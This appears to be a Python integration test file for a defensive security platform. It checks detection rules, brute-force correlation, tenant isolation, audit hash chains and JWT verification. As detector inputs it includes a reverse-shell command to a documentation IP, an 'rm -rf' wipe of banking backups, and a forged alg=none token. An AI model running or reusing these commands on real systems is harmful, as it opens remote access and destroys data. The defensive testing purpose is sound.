import pathlib
import time
import unittest
import uuid

from app.core.oidc import (
    TokenVerificationError,
    sign_hs256_test_jwt,
    verify_oidc_jwt,
)
from app.core.security import ActorPrincipal, AuthorizationError
from app.detection.engine import DetectionEngine, load_rules_from_directory
from app.repositories.storage import InMemorySovereignRepository
from app.services.pipeline import EventValidationError, SovereignDefensePipeline

RULES_DIR = pathlib.Path(__file__).resolve().parents[1] / "rules"
TENANT_BANK = "11111111-1111-4111-8111-111111111111"
TENANT_GOV = "22222222-2222-4222-8222-222222222222"


def make_event(
    tenant_id: str,
    event_type: str,
    payload: dict,
    occurred_at: str = "2026-12-12T10:15:00Z",
    hostname: str = "core-web-01.bank.local",
    event_id: str | None = None,
) -> dict:
    return {
        "schema_version": "0.1.0",
        "event_id": event_id or str(uuid.uuid4()),
        "tenant_id": tenant_id,
        "agent_id": "bd-linux-agent-01",
        "host": {
            "hostname": hostname,
            "os": "linux",
            "distro": "Ubuntu 24.04",
            "kernel": "6.8.0",
            "arch": "amd64",
        },
        "event_type": event_type,
        "severity_hint": "high",
        "occurred_at": occurred_at,
        "payload": payload,
    }


class Phase3IntegrationTests(unittest.TestCase):
    def setUp(self) -> None:
        self.rules = load_rules_from_directory(RULES_DIR)
        self.engine = DetectionEngine(self.rules)
        self.repo = InMemorySovereignRepository()
        self.pipeline = SovereignDefensePipeline(self.repo, self.engine)

        self.bank_agent = ActorPrincipal(
            sub="agent-bank-01",
            role="agent_ingestor",
            tenant_id=TENANT_BANK,
            mfa_verified=False,
        )
        self.gov_agent = ActorPrincipal(
            sub="agent-gov-01",
            role="agent_ingestor",
            tenant_id=TENANT_GOV,
            mfa_verified=False,
        )
        self.bank_soc_lead = ActorPrincipal(
            sub="soc-lead-bank",
            role="soc_lead",
            tenant_id=TENANT_BANK,
            mfa_verified=True,
        )
        self.bank_auditor = ActorPrincipal(
            sub="auditor-bank",
            role="auditor_readonly",
            tenant_id=TENANT_BANK,
            mfa_verified=True,
        )

    def test_bundled_sovereign_rules_load_cleanly(self) -> None:
        self.assertEqual(len(self.rules), 7)
        rule_ids = {r.rule_id for r in self.rules}
        self.assertIn("gs-fim-webroot-defacement-001", rule_ids)
        self.assertIn("gs-ransomware-backup-tamper-002", rule_ids)
        self.assertIn("gs-auth-bruteforce-corr-003", rule_ids)
        self.assertIn("gs-proc-reverse-shell-004", rule_ids)
        self.assertIn("gs-win-powershell-encoded-005", rule_ids)
        self.assertIn("gs-win-lsass-credential-dump-006", rule_ids)
        self.assertIn("gs-win-suspicious-service-install-007", rule_ids)

    def test_end_to_end_fim_defacement_detection_suppression_triage_and_worm_chain(self) -> None:
        # 1. Approved CI deployment bot modification must be suppressed (zero false positive)
        suppressed_evt = make_event(
            TENANT_BANK,
            "file_integrity",
            {
                "action": "modified",
                "path": "/var/www/html/index.php",
                "actor": "deploy-pipeline",
            },
        )
        res_suppressed = self.pipeline.ingest_event(self.bank_agent, suppressed_evt)
        self.assertEqual(res_suppressed["alerts_generated"], [])

        # 2. Unauthorized webshell creation fires critical bilingual alert
        attack_evt = make_event(
            TENANT_BANK,
            "file_integrity",
            {
                "action": "created",
                "path": "/var/www/html/uploads/shell.php",
                "actor": "www-data",
            },
        )
        res_attack = self.pipeline.ingest_event(self.bank_agent, attack_evt, request_id="req-001")
        self.assertFalse(res_attack["duplicate"])
        self.assertEqual(len(res_attack["alerts_generated"]), 1)

        alert = res_attack["alerts_generated"][0]
        self.assertEqual(alert["rule_id"], "gs-fim-webroot-defacement-001")
        self.assertEqual(alert["severity"], "critical")
        self.assertTrue(alert["ai_advisory_only"])
        self.assertIn("T1491.002", alert["mitre_techniques"])
        self.assertTrue(len(alert["title_bn"]) > 10)
        self.assertTrue(len(alert["title_en"]) > 10)

        # 3. Duplicate event_id is handled idempotently without duplicate alerts
        res_dup = self.pipeline.ingest_event(self.bank_agent, attack_evt)
        self.assertTrue(res_dup["duplicate"])
        self.assertEqual(res_dup["alerts_generated"], [])

        # 4. Bank SOC lead triages alert -> WORM audit entry appended
        triage = self.pipeline.triage_alert(
            actor=self.bank_soc_lead,
            tenant_id=TENANT_BANK,
            alert_id=alert["alert_id"],
            new_status="in_progress",
            note="Isolated affected webroot container pending forensic capture.",
            request_id="req-002",
        )
        self.assertEqual(triage["alert"]["status"], "in_progress")
        self.assertEqual(triage["audit_entry"]["action"], "alert.triaged")

        # 5. Auditor verifies intact SHA-256 WORM hash chain (alert.generated + alert.triaged)
        chain_check = self.pipeline.verify_tenant_audit_chain(self.bank_auditor, TENANT_BANK)
        self.assertEqual(chain_check["checked_entries"], 2)
        self.assertTrue(chain_check["valid"])

        # 6. Cross-tenant isolation: bank SOC lead cannot read government tenant alerts
        with self.assertRaises(AuthorizationError):
            self.pipeline.list_alerts(self.bank_soc_lead, TENANT_GOV)

    def test_bruteforce_time_window_correlation_and_tenant_bucket_isolation(self) -> None:
        # 4 failed logins on bank tenant + 2 on gov tenant must NOT cross-pollinate to fire 5
        for i in range(4):
            evt = make_event(
                TENANT_BANK,
                "auth_event",
                {"outcome": "failed", "service": "sshd", "source_ip": "198.51.100.77"},
                occurred_at=f"2026-12-12T10:20:0{i}Z",
            )
            res = self.pipeline.ingest_event(self.bank_agent, evt)
            self.assertEqual(res["alerts_generated"], [])

        for i in range(2):
            gov_evt = make_event(
                TENANT_GOV,
                "auth_event",
                {"outcome": "failed", "service": "sshd", "source_ip": "198.51.100.77"},
                occurred_at=f"2026-12-12T10:20:1{i}Z",
            )
            res = self.pipeline.ingest_event(self.gov_agent, gov_evt)
            self.assertEqual(res["alerts_generated"], [])

        # 5th failed login on bank tenant within 120s window fires correlated alert with 5 source IDs
        fifth_evt = make_event(
            TENANT_BANK,
            "auth_event",
            {"outcome": "failed", "service": "sshd", "source_ip": "198.51.100.77"},
            occurred_at="2026-12-12T10:20:30Z",
        )
        res_fifth = self.pipeline.ingest_event(self.bank_agent, fifth_evt)
        self.assertEqual(len(res_fifth["alerts_generated"]), 1)
        corr_alert = res_fifth["alerts_generated"][0]
        self.assertEqual(corr_alert["rule_id"], "gs-auth-bruteforce-corr-003")
        self.assertEqual(len(corr_alert["source_event_ids"]), 5)

    def test_ransomware_and_reverse_shell_rules_and_schema_rejection(self) -> None:
        ransom_evt = make_event(
            TENANT_BANK,
            "process_exec",
            {"cmdline": "rm -rf /backup/corebanking && echo done", "user": "root"},
        )
        res_ransom = self.pipeline.ingest_event(self.bank_agent, ransom_evt)
        self.assertEqual(res_ransom["alerts_generated"][0]["rule_id"], "gs-ransomware-backup-tamper-002")

        shell_evt = make_event(
            TENANT_BANK,
            "process_exec",
            {"cmdline": "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1", "user": "www-data"},
        )
        res_shell = self.pipeline.ingest_event(self.bank_agent, shell_evt)
        self.assertEqual(res_shell["alerts_generated"][0]["rule_id"], "gs-proc-reverse-shell-004")

        with self.assertRaises(EventValidationError):
            self.pipeline.ingest_event(self.bank_agent, {"schema_version": "bad"})

    def test_oidc_jwt_verifier_enforces_signature_expiry_mfa_and_rejects_alg_none(self) -> None:
        issuer = "http://keycloak:8080/realms/govshield"
        audience = "govshield-api"
        secret = "test-only-ephemeral-signing-secret-2026"
        now = time.time()

        valid_token = sign_hs256_test_jwt(
            {
                "iss": issuer,
                "aud": audience,
                "sub": "soc-lead-01",
                "tenant_id": TENANT_BANK,
                "realm_access": {"roles": ["soc_lead"]},
                "amr": ["pwd", "otp"],
                "exp": int(now + 600),
            },
            secret,
        )
        actor = verify_oidc_jwt(valid_token, issuer, audience, hs256_secret=secret, now_epoch=now)
        self.assertEqual(actor.sub, "soc-lead-01")
        self.assertEqual(actor.role, "soc_lead")
        self.assertEqual(actor.tenant_id, TENANT_BANK)
        self.assertTrue(actor.mfa_verified)

        # Reject tampered signature
        with self.assertRaises(TokenVerificationError):
            verify_oidc_jwt(valid_token + "x", issuer, audience, hs256_secret=secret, now_epoch=now)

        # Reject expired token
        expired_token = sign_hs256_test_jwt(
            {
                "iss": issuer,
                "aud": audience,
                "sub": "soc-lead-01",
                "tenant_id": TENANT_BANK,
                "realm_access": {"roles": ["soc_lead"]},
                "exp": int(now - 10),
            },
            secret,
        )
        with self.assertRaises(TokenVerificationError):
            verify_oidc_jwt(expired_token, issuer, audience, hs256_secret=secret, now_epoch=now)

        # Reject unsigned alg=none JWT
        alg_none = "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhdHRhY2tlciJ9."
        with self.assertRaises(TokenVerificationError):
            verify_oidc_jwt(alg_none, issuer, audience, hs256_secret=secret, now_epoch=now)


if __name__ == "__main__":
    unittest.main()
